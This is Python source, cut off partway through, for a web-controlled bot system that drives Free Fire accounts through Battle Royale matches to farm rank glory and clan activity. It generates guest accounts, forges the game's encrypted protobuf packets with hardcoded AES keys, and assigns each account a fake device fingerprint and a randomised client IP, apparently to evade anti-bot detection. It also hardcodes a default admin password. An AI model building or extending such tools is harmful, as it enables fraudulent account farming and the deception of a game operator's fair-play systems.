# -*- coding: utf-8 -*-
# ==============================================================================
#  DT40 BR RANK GLORY — Master Web System & Core Automation
#  Brand: DT40 | Mode: Battle Royale (BR Rank Glory) | Architecture: AIOHTTP Web
# ==============================================================================

import asyncio
import base64
import hashlib
import hmac
import itertools
import json
import os
import random
import re
import secrets
import socket
import ssl
import string
import struct
import sys
import time
import traceback
import uuid
import warnings
from datetime import datetime
from typing import Any, Dict, List, Optional, Tuple

if sys.platform == "win32":
    try:
        if hasattr(sys.stdout, "reconfigure"):
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
            sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
else:
    try:
        import resource
        _soft_fd, _hard_fd = resource.getrlimit(resource.RLIMIT_NOFILE)
        _target_fd = min(65535, _hard_fd) if _hard_fd and _hard_fd > 0 else 65535
        if _soft_fd < _target_fd:
            resource.setrlimit(resource.RLIMIT_NOFILE, (_target_fd, _hard_fd))
    except Exception:
        pass
    try:
        import uvloop
        uvloop.install()
    except Exception:
        pass

warnings.filterwarnings("ignore")
try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass

import aiohttp
import aiohttp.web
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import httpx
from protobuf_decoder.protobuf_decoder import Parser

import JXEFF_pb2
import JXETeam_pb2
import thunderFF_pb2
import StartMatch_pb2
import reqClan_pb2
import infoClan_pb2
from message_ids import MESSAGE_ID_TO_NAME
from guest_generator import AccountGenerator, build_login_and_data_payloads

# ==================== CONFIGURATION ====================
CURRENT_DIR = os.path.dirname(os.path.abspath(__file__))
WEB_HOST = "0.0.0.0"
WEB_PORT = int(os.environ.get("PORT", 20000))

ACCOUNTS_FILE = os.path.join(CURRENT_DIR, "accounts.json")
TOKEN_CACHE_FILE = os.path.join(CURRENT_DIR, "token_cache.json")
DEVICES_FILE = os.path.join(CURRENT_DIR, "devices.json")
GLORY_FILE = os.path.join(CURRENT_DIR, "glory.json")
CLAN_HISTORY_FILE = os.path.join(CURRENT_DIR, "clan_history.json")
USERS_FILE = os.path.join(CURRENT_DIR, "users.json")
COUPONS_FILE = os.path.join(CURRENT_DIR, "coupons.json")
NOTICES_FILE = os.path.join(CURRENT_DIR, "notices.json")
TEAMS_DIR = os.path.join(CURRENT_DIR, "teams")
TEMPLATES_DIR = os.path.join(CURRENT_DIR, "templates")
ASSETS_DIR = os.path.join(CURRENT_DIR, "assets")

os.makedirs(TEAMS_DIR, exist_ok=True)
os.makedirs(TEMPLATES_DIR, exist_ok=True)
os.makedirs(ASSETS_DIR, exist_ok=True)

TOKEN_CACHE_TTL = 21600
ADMIN_USERNAME = os.environ.get("ADMIN_USERNAME", "DT40")
ADMIN_PASSWORD = os.environ.get("ADMIN_PASSWORD", "DEVELOPER_TEAM_40_PYTHON")

# ==================== SECRET ADMIN COUPON (OWNER ONLY) ====================
# Change this to your own secret code. This code unlocks the Admin Panel from the Coupon field.
# ⚠️ KEEP THIS SECRET. Do NOT put it in any HTML file.
ADMIN_SECRET_CODE = os.environ.get("ADMIN_SECRET_CODE", "YOUR_SECRET_ADMIN_CODE_HERE")

# Battle Royale Configuration (Strictly BR Mode)
BR_MODE_ID = 1
BR_MAP_ID = 1

TEAM_MODE = True
TEAM_SIZE = 4
TEAM_BOTS = 4
START_MATCH_INTERVAL = 0.15
NEW_MATCH_DELAY = 0.05
MAX_MATCH_DURATION = 1500
MATCH_IDLE_TIMEOUT = 30.0

TEAM_PEER_WAIT_TIMEOUT = 10.0
TEAM_CREATE_WAIT = 0.2
TEAM_INVITE_CYCLE_WAIT = 0.2
TEAM_INVITE_MAX_TIME = 30.0
TEAM_HEARTBEAT_INTERVAL = 0.8
TEAM_IDLE_ITERS_TEAM = 120
TEAM_MEMBER_START_DELAY = 0.15
TEAM_FINAL_WAIT = 0.1
TEAM_READY_DELAY = 0.1

# AES & Keystreams
AES_KEY = bytes([89, 103, 38, 116, 99, 37, 68, 69, 117, 104, 54, 37, 90, 99, 94, 56])
AES_IV = bytes([54, 111, 121, 90, 68, 114, 50, 50, 69, 51, 121, 99, 104, 106, 77, 37])
KEYSTREAM = bytes([
    0x30, 0x30, 0x30, 0x32, 0x30, 0x31, 0x37, 0x30, 0x30, 0x30, 0x30, 0x30, 0x32, 0x30, 0x31, 0x37,
    0x30, 0x30, 0x30, 0x30, 0x30, 0x32, 0x30, 0x31, 0x37, 0x30, 0x30, 0x30, 0x30, 0x30, 0x32, 0x30
])

HEX_KEY = "2ee44819e9b4598845141067b281621874d0d5d7af9d8f7e00c1e54715b7d1e3"
API_KEY = HEX_KEY.encode()

REGION_LANG = {
    "ME": "ar", "IND": "hi", "ID": "id", "VN": "vi", "TH": "th", "BD": "bn",
    "PK": "ur", "TW": "zh", "RU": "ru", "SAC": "es", "BR": "pt", "NA": "en",
    "SG": "en", "US": "en"
}

REGION_CLIENT_URLS = {
    "IND": "https://clientbp.freefireind.in",
    "BR": "https://client.us.freefiremobile.com",
    "US": "https://client.us.freefiremobile.com",
    "NA": "https://client.us.freefiremobile.com",
    "SAC": "https://client.us.freefiremobile.com",
}


def _default_client_url(region: str = "BD") -> str:
    return REGION_CLIENT_URLS.get(str(region or "BD").upper(), "https://clientbp.ppmainecoonghj.com")


def _normalize_server_url(url: Optional[str], region: str = "BD") -> str:
    reg = str(region or "BD").upper()
    u = str(url or "").strip().rstrip("/")
    if reg == "IND":
        if not u or "client.ind.freefiremobile.com" in u or "ppmainecoonghj.com" in u:
            return "https://clientbp.freefireind.in"
    return u or _default_client_url(reg)


_sessions: Dict[str, dict] = {}
_team_states: Dict[str, dict] = {}
_global_match_counter: Dict[str, int] = {}
_global_match_lock = asyncio.Lock()


# ==================== TERMINAL OUTPUT & LOGGING ====================
class Colors:
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    RED = "\033[91m"
    BLUE = "\033[94m"
    MAGENTA = "\033[95m"
    CYAN = "\033[96m"
    WHITE = "\033[97m"
    RESET = "\033[0m"


def print_colored(text: str, color: str = Colors.WHITE):
    print(f"{color}{text}{Colors.RESET}", flush=True)


def print_success(text: str):
    print_colored(f"[DT40 OK] {text}", Colors.GREEN)


def print_error(text: str):
    print_colored(f"[DT40 ERR] {text}", Colors.RED)


def print_warning(text: str):
    print_colored(f"[DT40 WARN] {text}", Colors.YELLOW)


def print_info(text: str):
    print_colored(f"[DT40 INFO] {text}", Colors.CYAN)


# ==================== BOT STATE ====================
class BotState:
    def __init__(self):
        self.accounts: Dict[str, dict] = {}
        self.account_credentials: Dict[str, dict] = {}
        self.account_workers: Dict[str, asyncio.Task] = {}
        self.auth_to_game_id: Dict[str, str] = {}
        self.game_to_auth_id: Dict[str, str] = {}
        self.writers: Dict[str, list] = {}
        self.logs: List[dict] = []
        self.total_matches = 0
        self.matches_started = 0
        self.total_exp_gained = 0
        self.create_progress: List[str] = []
        self.creating = False
        self.create_meta: Dict[str, Any] = {
            "active": False,
            "step": 0,
            "done": 0,
            "total": 4,
            "region": "BD",
            "clan_id": "",
            "started_at": 0.0,
            "stage_text": "Idle",
        }
        self.start_time = time.time()
        self.paused: set = set()
        self.on_match_complete_cb = None

    def log(self, msg: str, level: str = "info"):
        try:
            t = datetime.now().strftime("%H:%M:%S")
            self.logs.append({"t": time.time(), "time": t, "message": str(msg), "level": level})
            if len(self.logs) > 600:
                self.logs = self.logs[-600:]
            lvl = (level or "info").lower()
            color = Colors.CYAN if lvl == "info" else (Colors.GREEN if lvl in ("success", "ok") else (Colors.RED if lvl == "error" else Colors.YELLOW))
            print_colored(f"[{t}] [DT40-{lvl.upper()}] {msg}", color)
        except Exception:
            pass

    def _resolve_uid(self, uid: Any) -> str:
        s = str(uid)
        if s in self.accounts:
            return s
        mapped = self.auth_to_game_id.get(s)
        if mapped and mapped in self.accounts:
            return mapped
        mapped2 = self.game_to_auth_id.get(s)
        if mapped2 and mapped2 in self.accounts:
            return mapped2
        return mapped or s

    def get_account(self, uid: Any) -> dict:
        if not uid:
            return {}
        return self.accounts.get(self._resolve_uid(uid), {})

    def register_account(self, uid, nickname, region="BD", level=1, exp=0,
                         likes=0, token=None, auth_uid=None, group_id=None, clan_id=None):
        uid = str(uid)
        auth_s = str(auth_uid) if auth_uid else None
        existing = dict(self.accounts.get(uid, {}))
        if auth_s and auth_s != uid and auth_s in self.accounts:
            old_rec = self.accounts.pop(auth_s)
            for k, v in old_rec.items():
                existing.setdefault(k, v)
        if auth_s:
            self.auth_to_game_id[auth_s] = uid
            self.game_to_auth_id[uid] = auth_s
            if auth_s in self.paused:
                self.paused.add(uid)
        prev_status = existing.get("status")
        cur_status = prev_status if prev_status in ("PAUSED", "IN_MATCH", "SEARCHING", "IN_TEAM") else "ONLINE"
        self.accounts[uid] = {
            "uid": uid,
            "account_id": uid,
            "nickname": nickname,
            "region": region,
            "level": level,
            "exp": exp,
            "likes": likes,
            "token": token or existing.get("token"),
            "auth_uid": auth_s or existing.get("auth_uid"),
            "group_id": group_id or existing.get("group_id"),
            "clan_id": clan_id or existing.get("clan_id"),
            "status": cur_status,
            "current_exp": exp,
            "initial_exp": existing.get("initial_exp", exp),
            "gained_exp": existing.get("gained_exp", 0),
            "matches": existing.get("matches", 0),
            "matches_played": existing.get("matches", 0),
            "active_matches": existing.get("active_matches", 0),
            "last_match_time": existing.get("last_match_time", "Ready"),
            "is_paused": (cur_status == "PAUSED"),
            "updated_at": time.time(),
        }

    def update_status(self, uid, status, matches=None):
        key = self._resolve_uid(uid)
        if key in self.accounts:
            self.accounts[key]["status"] = status
            if matches is not None:
                self.accounts[key]["active_matches"] = int(matches)
            self.accounts[key]["is_paused"] = (status == "PAUSED")
            self.accounts[key]["updated_at"] = time.time()

    def update_exp(self, uid, exp, level=None):
        key = self._resolve_uid(uid)
        if key in self.accounts:
            a = self.accounts[key]
            old = a.get("current_exp", 0)
            if exp > old:
                diff = exp - old
                a["gained_exp"] = a.get("gained_exp", 0) + diff
                self.total_exp_gained += diff
            a["current_exp"] = exp
            a["exp"] = exp
            if level:
                a["level"] = level
            a["updated_at"] = time.time()

    def increment_match(self, uid):
        self.total_matches += 1
        key = self._resolve_uid(uid)
        if key in self.accounts:
            m = self.accounts[key].get("matches", 0) + 1
            self.accounts[key]["matches"] = m
            self.accounts[key]["matches_played"] = m
            self.accounts[key]["last_match_time"] = datetime.now().strftime("%H:%M:%S")
            self.accounts[key]["updated_at"] = time.time()

    def increment_match_started(self):
        self.matches_started += 1

    def is_paused(self, uid: str) -> bool:
        s = str(uid)
        key = self._resolve_uid(s)
        alt = self.game_to_auth_id.get(key)
        return (s in self.paused) or (key in self.paused) or (bool(alt) and alt in self.paused)

    def toggle_pause(self, uid: str, state: Optional[bool] = None) -> bool:
        s = str(uid)
        key = self._resolve_uid(s)
        alt = self.game_to_auth_id.get(key)
        if state is None:
            state = not self.is_paused(s)
        targets = {x for x in (s, key, alt) if x}
        if state:
            self.paused.update(targets)
            self.update_status(key, "PAUSED")
        else:
            self.paused.difference_update(targets)
            self.update_status(key, "ONLINE")
        return state

    def register_writer(self, uid, w):
        self.writers.setdefault(str(uid), []).append(w)

    def unregister_writer(self, uid, w):
        try:
            self.writers.get(str(uid), []).remove(w)
        except Exception:
            pass

    def close_writers_for_account(self, uid):
        for w in list(self.writers.get(str(uid), [])):
            try:
                w.close()
            except Exception:
                pass
        self.writers[str(uid)] = []


bot_state = BotState()

import br_engine
br_engine.set_bot_state(bot_state)


# ==================== GLORY PERSISTENCE ====================
_glory_memo: Optional[int] = None


def _load_glory() -> int:
    global _glory_memo
    if _glory_memo is not None:
        return _glory_memo
    if os.path.exists(GLORY_FILE):
        try:
            with open(GLORY_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                _glory_memo = int(data.get("glory", 0))
                return _glory_memo
        except Exception:
            pass
    return 0


def _save_glory(n: int) -> None:
    global _glory_memo
    _glory_memo = int(n)
    try:
        with open(GLORY_FILE, "w", encoding="utf-8") as f:
            json.dump({"glory": n, "updated_at": datetime.now().isoformat()}, f, separators=(",", ":"))
    except Exception:
        pass


async def add_glory(n: int = 1) -> int:
    cur = _load_glory()
    new_val = cur + n
    _save_glory(new_val)
    bot_state.log(f"[GLORY] Updated: {cur} -> {new_val} (+{n})", "success")
    return new_val


# ==================== MATCH COUNTERS ====================
async def _inc_match(uid: str) -> int:
    async with _global_match_lock:
        val = _global_match_counter.get(str(uid), 0) + 1
        _global_match_counter[str(uid)] = val
        return val


async def _dec_match(uid: str) -> int:
    async with _global_match_lock:
        val = max(0, _global_match_counter.get(str(uid), 0) - 1)
        _global_match_counter[str(uid)] = val
        return val


async def _get_match_count(uid: str) -> int:
    async with _global_match_lock:
        return _global_match_counter.get(str(uid), 0)


async def _get_total_match_count() -> int:
    async with _global_match_lock:
        return sum(_global_match_counter.values())


# ==================== USERS & COUPONS ====================
def load_users() -> dict:
    if not os.path.exists(USERS_FILE):
        default_users = {
            "admin": {
                "password": hashlib.sha256(ADMIN_PASSWORD.encode()).hexdigest(),
                "is_admin": True,
                "credits": 999999,
                "guilds": [],
                "created": time.time(),
            }
        }
        save_users(default_users)
        return default_users
    try:
        with open(USERS_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
            # Ensure admin account is synced with ADMIN_PASSWORD ("DT40")
            admin_pwd_hash = hashlib.sha256(ADMIN_PASSWORD.encode()).hexdigest()
            if "admin" not in data or data.get("admin", {}).get("password") != admin_pwd_hash:
                data["admin"] = {
                    "password": admin_pwd_hash,
                    "is_admin": True,
                    "credits": 999999,
                    "guilds": data.get("admin", {}).get("guilds", []),
                    "created": data.get("admin", {}).get("created", time.time()),
                }
                save_users(data)
            return data
    except Exception:
        return {}


def save_users(users: dict):
    with open(USERS_FILE, "w", encoding="utf-8") as f:
        json.dump(users, f, indent=2)


def load_coupons() -> dict:
    if not os.path.exists(COUPONS_FILE):
        default_coupons = {
            "DT40-PRO-GLORY": {"credits": 500, "created": time.time(), "used_by": None},
            "DT40-WELCOME": {"credits": 50, "created": time.time(), "used_by": None},
        }
        save_coupons(default_coupons)
        return default_coupons
    try:
        with open(COUPONS_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}


def save_coupons(coupons: dict):
    with open(COUPONS_FILE, "w", encoding="utf-8") as f:
        json.dump(coupons, f, indent=2)


def load_notices() -> list:
    if not os.path.exists(NOTICES_FILE):
        return []
    try:
        with open(NOTICES_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return []


def save_notices(notices: list):
    with open(NOTICES_FILE, "w", encoding="utf-8") as f:
        json.dump(notices, f, indent=2)


def _hash_password(pw: str) -> str:
    return hashlib.sha256(pw.encode()).hexdigest()


def _make_session_token() -> str:
    return secrets.token_urlsafe(32)


def _current_user(request):
    token = request.cookies.get("session")
    if not token or token not in _sessions:
        return None
    return _sessions[token]


# ==================== TEAMS STORAGE ====================
def _next_unique_group_id(clan_id: str) -> str:
    base = str(clan_id).strip()
    if not os.path.exists(os.path.join(TEAMS_DIR, f"group_{base}.json")) and not any(
        f.startswith(f"group_{base}_") and f.endswith(".json") for f in os.listdir(TEAMS_DIR)
    ):
        return base
    idx = 2 if os.path.exists(os.path.join(TEAMS_DIR, f"group_{base}.json")) else 1
    while os.path.exists(os.path.join(TEAMS_DIR, f"group_{base}_{idx}.json")):
        idx += 1
    return f"{base}_{idx}"


_teams_memo: Optional[list] = None
_teams_memo_time: float = 0.0
_TEAMS_MEMO_TTL = 2.5


def _invalidate_teams_memo():
    global _teams_memo, _teams_memo_time
    _teams_memo = None
    _teams_memo_time = 0.0


def save_team_file(clan_id: str, region: str, accounts: list, group_id: Optional[str] = None) -> str:
    gid = str(group_id).strip() if group_id else _next_unique_group_id(str(clan_id))
    path = os.path.join(TEAMS_DIR, f"group_{gid}.json")
    data = {
        "clan_id": str(clan_id),
        "region": str(region).upper(),
        "group_id": gid,
        "created_at": time.time(),
        "accounts": accounts,
    }
    with open(path, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)
    _invalidate_teams_memo()
    return gid


def load_all_team_files() -> list:
    global _teams_memo, _teams_memo_time
    now = time.time()
    if _teams_memo is not None and (now - _teams_memo_time) < _TEAMS_MEMO_TTL:
        return [dict(t) for t in _teams_memo]
    teams = []
    if not os.path.exists(TEAMS_DIR):
        return teams
    for f in os.listdir(TEAMS_DIR):
        if f.startswith("group_") and f.endswith(".json"):
            try:
                with open(os.path.join(TEAMS_DIR, f), "r", encoding="utf-8") as fp:
                    d = json.load(fp)
                    accs = d.get("accounts", [])
                    if accs:
                        d["uids"] = [str(a.get("uid")) for a in accs if a.get("uid")]
                        d["account_ids"] = [str(a.get("account_id")) for a in accs if a.get("account_id")]
                        d["count"] = len(accs)
                        teams.append(d)
            except Exception:
                pass
    _teams_memo = teams
    _teams_memo_time = now
    return [dict(t) for t in teams]


# ==================== TOKEN CACHE & DEVICES (LEVEL-UP-OUT) ====================
_token_cache_memo: Dict[str, Any] = {}
_token_cache_memo_time: float = 0.0
_TOKEN_CACHE_MEMO_TTL = 60.0

def _json_serializer(obj):
    if isinstance(obj, (bytes, bytearray)):
        return {"__bytes_hex__": bytes(obj).hex()}
    raise TypeError(f"Type {type(obj)} not serializable")

def _json_deserializer(obj):
    if isinstance(obj, dict):
        if "__bytes_hex__" in obj and len(obj) == 1:
            try:
                return bytes.fromhex(obj["__bytes_hex__"])
            except Exception:
                return b""
        return {k: _json_deserializer(v) for k, v in obj.items()}
    if isinstance(obj, list):
        return [_json_deserializer(x) for x in obj]
    return obj

def _load_token_cache() -> dict:
    global _token_cache_memo, _token_cache_memo_time
    now = time.time()
    if _token_cache_memo and (now - _token_cache_memo_time) < _TOKEN_CACHE_MEMO_TTL:
        return _token_cache_memo
    if os.path.exists(TOKEN_CACHE_FILE):
        try:
            with open(TOKEN_CACHE_FILE, "r", encoding="utf-8") as f:
                content = f.read().strip()
            if content:
                parsed = _json_deserializer(json.loads(content))
                if isinstance(parsed, dict):
                    _token_cache_memo = parsed
                    _token_cache_memo_time = now
                    return parsed
        except Exception:
            pass
    return {}


def _save_token_cache(cache: dict) -> None:
    global _token_cache_memo, _token_cache_memo_time
    try:
        tmp = TOKEN_CACHE_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(cache, f, separators=(",", ":"), default=_json_serializer)
        os.replace(tmp, TOKEN_CACHE_FILE)
        _token_cache_memo = cache
        _token_cache_memo_time = time.time()
    except Exception:
        pass


def cache_get(uid: str) -> Optional[dict]:
    cache = _load_token_cache()
    entry = cache.get(str(uid))
    if not entry:
        return None
    ts = entry.get("cached_at") or entry.get("timestamp") or 0
    if time.time() - ts > TOKEN_CACHE_TTL:
        del cache[str(uid)]
        _save_token_cache(cache)
        return None
    if isinstance(entry.get("aes_ak"), str) and entry["aes_ak"]:
        try: entry["aes_ak"] = bytes.fromhex(entry["aes_ak"])
        except Exception: entry["aes_ak"] = AES_KEY
    if isinstance(entry.get("iv_i"), str) and entry["iv_i"]:
        try: entry["iv_i"] = bytes.fromhex(entry["iv_i"])
        except Exception: entry["iv_i"] = AES_IV
    return entry


def cache_set(uid: str, data: dict) -> None:
    cache = _load_token_cache()
    entry = dict(data)
    jitter = random.uniform(-TOKEN_CACHE_TTL * 0.20, TOKEN_CACHE_TTL * 0.20)
    now_t = time.time() + jitter
    entry["timestamp"] = now_t
    entry["cached_at"] = now_t
    cache[str(uid)] = entry
    _save_token_cache(cache)


def cache_invalidate(uid: str) -> None:
    cache = _load_token_cache()
    if str(uid) in cache:
        del cache[str(uid)]
        _save_token_cache(cache)


def _get_device_for_uid(uid: str) -> dict:
    devs = {}
    if os.path.exists(DEVICES_FILE):
        try:
            with open(DEVICES_FILE, "r", encoding="utf-8") as f:
                d = json.load(f)
                if isinstance(d, dict):
                    devs = d
        except Exception:
            devs = {}
    k = str(uid)
    if k in devs and isinstance(devs[k], dict) and devs[k].get("unique_device_id"):
        if not devs[k].get("client_ip"):
            devs[k]["client_ip"] = random.choice([
                f"103.{random.randint(4,15)}.{random.randint(0,255)}.{random.randint(1,254)}",
                f"27.{random.randint(123,147)}.{random.randint(0,255)}.{random.randint(1,254)}",
                f"202.{random.randint(134,140)}.{random.randint(0,255)}.{random.randint(1,254)}",
            ])
        return devs[k]
    nd = {
        "unique_device_id": f"Google|{uuid.uuid4()}",
        "client_ip": random.choice([
            f"103.{random.randint(4,15)}.{random.randint(0,255)}.{random.randint(1,254)}",
            f"27.{random.randint(123,147)}.{random.randint(0,255)}.{random.randint(1,254)}",
            f"202.{random.randint(134,140)}.{random.randint(0,255)}.{random.randint(1,254)}",
            f"110.{random.randint(232,235)}.{random.randint(0,255)}.{random.randint(1,254)}",
        ]),
        "brand": "Xiaomi",
        "model": "Xiaomi POCO X3",
        "gpu_renderer": "Adreno (TM) 618",
        "system_software": "Android OS 10 / API-29 (QQ3A.200805.001/135998ea76)",
    }
    devs[k] = nd
    try:
        tmp = DEVICES_FILE + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            json.dump(devs, f, indent=2)
        os.replace(tmp, DEVICES_FILE)
    except Exception:
        pass
    return nd


# ==================== NETWORK & DNS HELPERS ====================
_APP_DNS_CACHE: Dict[str, Tuple[str, float]] = {}
_APP_DNS_CACHE_TTL = 300.0
_APP_HTTP_CLIENT: Optional[httpx.AsyncClient] = None


def _get_app_http_client() -> httpx.AsyncClient:
    global _APP_HTTP_CLIENT
    if _APP_HTTP_CLIENT is None:
        lim = httpx.Limits(max_connections=60, max_keepalive_connections=20)
        try:
            tr = httpx.AsyncHTTPTransport(verify=False, local_address="0.0.0.0", retries=1)
            _APP_HTTP_CLIENT = httpx.AsyncClient(timeout=8.0, verify=False, limits=lim, transport=tr)
        except Exception:
            _APP_HTTP_CLIENT = httpx.AsyncClient(timeout=8.0, verify=False, limits=lim)
    return _APP_HTTP_CLIENT


async def resolve_host_cloudflare(hostname: str) -> str:
    try:
        socket.inet_aton(hostname)
        return hostname
    except Exception:
        pass
    now = time.time()
    cached = _APP_DNS_CACHE.get(hostname)
    if cached and now < cached[1]:
        return cached[0]
    try:
        loop = asyncio.get_running_loop()
        info = await asyncio.wait_for(loop.getaddrinfo(hostname, None, family=socket.AF_INET), timeout=2.0)
        if info:
            ip = info[0][4][0]
            _APP_DNS_CACHE[hostname] = (ip, now + _APP_DNS_CACHE_TTL)
            return ip
    except Exception:
        pass
    for url, hdrs in (
        (f"https://1.1.1.1/dns-query?name={hostname}&type=A", {"accept": "application/dns-json", "Host": "cloudflare-dns.com"}),
        (f"https://8.8.8.8/resolve?name={hostname}&type=A", {"accept": "application/json"}),
    ):
        try:
            cli = _get_app_http_client()
            resp = await cli.get(url, headers=hdrs, timeout=2.5)
            if resp.status_code == 200:
                answers = resp.json().get("Answer", [])
                ips = [a["data"] for a in answers if a.get("type") == 1]
                if ips:
                    ip = ips[0]
                    _APP_DNS_CACHE[hostname] = (ip, now + _APP_DNS_CACHE_TTL)
                    return ip
        except Exception:
            pass
    return hostname


def optimize_tcp_socket(sock: socket.socket):
    try:
        sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
    except Exception:
        pass


def optimize_udp_socket(sock: socket.socket):
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 262144)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 262144)
    except Exception:
        pass


# ==================== PROTOBUF & CRYPTO PRIMITIVES ====================
def encode_varint(n: int) -> bytes:
    if n < 0:
        return b""
    res = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            res.append(b | 0x80)
        else:
            res.append(b)
            break
    return bytes(res)


def decode_varint(data: bytes, offset: int) -> Tuple[Optional[int], int]:
    result = 0
    shift = 0
    while offset < len(data):
        b = data[offset]
        offset += 1
        result |= (b & 0x7F) << shift
        if not (b & 0x80):
            return result, offset
        shift += 7
        if shift > 64:
            return None, offset
    return None, offset


def decode_protobuf_dict(data: bytes) -> dict:
    result: Dict[str, Any] = {}
    offset = 0
    while offset < len(data):
        tag, offset = decode_varint(data, offset)
        if tag is None:
            break
        wire_type = tag & 0x07
        field_num = str(tag >> 3)
        if wire_type == 0:
            val, offset = decode_varint(data, offset)
            result[field_num] = {"type": "int", "data": val}
        elif wire_type == 2:
            length, offset = decode_varint(data, offset)
            if length is None or offset + length > len(data):
                break
            val_bytes = data[offset:offset + length]
            offset += length
            try:
                result[field_num] = {"type": "str", "data": val_bytes.decode("utf-8")}
            except Exception:
                result[field_num] = {"type": "bytes", "data": val_bytes}
        else:
            break
    return result


def decode_protobuf_2(data: bytes) -> dict:
    try:
        from protobuf_decoder.protobuf_decoder import Parser
        parsed = Parser().parse(data)
        out = {}
        for f in parsed:
            val = getattr(f, "data", None) or getattr(f, "value", None)
            out[f.id] = {"data": val}
        return out
    except Exception:
        return {}


def _raw_fields_multi(buf: bytes) -> dict:
    out: Dict[int, list] = {}
    pos = 0
    n = len(buf)
    while pos < n:
        tag = 0
        shift = 0
        while pos < n:
            b = buf[pos]
            pos += 1
            tag |= (b & 0x7F) << shift
            if not (b & 0x80):
                break
            shift += 7
            if shift > 63:
                return out
        fn = tag >> 3
        wt = tag & 7
        if fn <= 0:
            return out
        if wt == 0:
            val = 0
            shift = 0
            while pos < n:
                b = buf[pos]
                pos += 1
                val |= (b & 0x7F) << shift
                if not (b & 0x80):
                    break
                shift += 7
            out.setdefault(fn, []).append(("varint", val))
        elif wt == 1:
            if pos + 8 > n:
                return out
            pos += 8
        elif wt == 2:
            ln = 0
            shift = 0
            while pos < n:
                b = buf[pos]
                pos += 1
                ln |= (b & 0x7F) << shift
                if not (b & 0x80):
                    break
                shift += 7
            if ln < 0 or pos + ln > n:
                return out
            out.setdefault(fn, []).append(("bytes", buf[pos:pos + ln]))
            pos += ln
        elif wt == 5:
            if pos + 4 > n:
                return out
            pos += 4
        else:
            return out
    return out


def _extract_member_glory(raw_bytes: bytes) -> Dict[str, int]:
    res: Dict[str, int] = {}
    if not raw_bytes or len(raw_bytes) < 6:
        return res
    for off in (0, 64, 48, 32, 16):
        if len(raw_bytes) <= off + 4:
            continue
        chunk = raw_bytes[off:]
        try:
            pb = infoClan_pb2.GuildInfoResponse()
            pb.ParseFromString(chunk)
            if pb.members:
                for m in pb.members:
                    muid = str(getattr(m.basicInfo, "uid", 0) or 0)
                    if muid and muid != "0":
                        res[muid] = int(getattr(m, "weeklyActivity", 0) or getattr(m, "contribution", 0) or getattr(m, "totalActivity", 0) or 0)
                if res:
                    return res
        except Exception:
            pass
        try:
            top = _raw_fields_multi(chunk)
            for fn in (1, 2):
                for wt, val in top.get(fn, []):
                    if wt != "bytes":
                        continue
                    mf = _raw_fields_multi(val)
                    bi_list = [v for t, v in mf.get(1, []) if t == "bytes"]
                    if not bi_list:
                        continue
                    bi = _raw_fields_multi(bi_list[0])
                    uid_vals = [v for t, v in bi.get(1, []) if t == "varint"]
                    if not uid_vals:
                        continue
                    muid = str(uid_vals[0])
                    if not muid or muid == "0":
                        continue
                    wk = 0
                    for gfn in (10, 13, 11):
                        gvals = [v for t, v in mf.get(gfn, []) if t == "varint"]
                        if gvals and int(gvals[0]) > 0:
                            wk = int(gvals[0])
                            break
                    res[muid] = wk
            if res:
                return res
        except Exception:
            pass
    return res


def create_proto(fields: Dict[Any, Any]) -> bytes:
    buf = bytearray()
    for field_num, value in fields.items():
        fn = int(field_num)
        if isinstance(value, int):
            buf.extend(encode_varint((fn << 3) | 0))
            buf.extend(encode_varint(value))
        elif isinstance(value, str):
            enc = value.encode("utf-8")
            buf.extend(encode_varint((fn << 3) | 2))
            buf.extend(encode_varint(len(enc)))
            buf.extend(enc)
        elif isinstance(value, (bytes, bytearray)):
            buf.extend(encode_varint((fn << 3) | 2))
            buf.extend(encode_varint(len(value)))
            buf.extend(value)
        elif isinstance(value, dict):
            sub = create_proto(value)
            buf.extend(encode_varint((fn << 3) | 2))
            buf.extend(encode_varint(len(sub)))
            buf.extend(sub)
        elif isinstance(value, list):
            for item in value:
                if isinstance(item, dict):
                    sub = create_proto(item)
                    buf.extend(encode_varint((fn << 3) | 2))
                    buf.extend(encode_varint(len(sub)))
                    buf.extend(sub)
    return bytes(buf)


async def aes_encrypt(payload: bytes, key: Any, iv: Any) -> bytes:
    if isinstance(key, str):
        try: key = bytes.fromhex(key)
        except Exception: key = AES_KEY
    elif isinstance(key, dict) and "__bytes_hex__" in key:
        try: key = bytes.fromhex(key["__bytes_hex__"])
        except Exception: key = AES_KEY
    elif not isinstance(key, (bytes, bytearray)) or len(key) != 16:
        key = AES_KEY
    if isinstance(iv, str):
        try: iv = bytes.fromhex(iv)
        except Exception: iv = AES_IV
    elif isinstance(iv, dict) and "__bytes_hex__" in iv:
        try: iv = bytes.fromhex(iv["__bytes_hex__"])
        except Exception: iv = AES_IV
    elif not isinstance(iv, (bytes, bytearray)) or len(iv) != 16:
        iv = AES_IV
    cipher = AES.new(key, AES.MODE_CBC, iv)
    return cipher.encrypt(pad(payload, AES.block_size))


def encrypt_aes(hex_data: str) -> str:
    cipher = AES.new(AES_KEY, AES.MODE_CBC, AES_IV)
    return cipher.encrypt(pad(bytes.fromhex(hex_data), AES.block_size)).hex()


def create_packet(Pk: str, N: str, K: bytes, V: bytes) -> bytes:
    A = encrypt_aes(Pk)
    O = len(A) // 2
    H = hex(O)[2:]
    H = H if len(H) > 1 else "0" + H
    data = N + "0" * (8 - len(H)) + H + A
    return bytes.fromhex(data)


async def build_tcp_startup_packet(account_id, token, server_time, key, iv, region="BD", typ="OnLine") -> str:
    uid_hex = f"{int(account_id):016x}"
    ts_hex = f"{int(server_time):08x}"
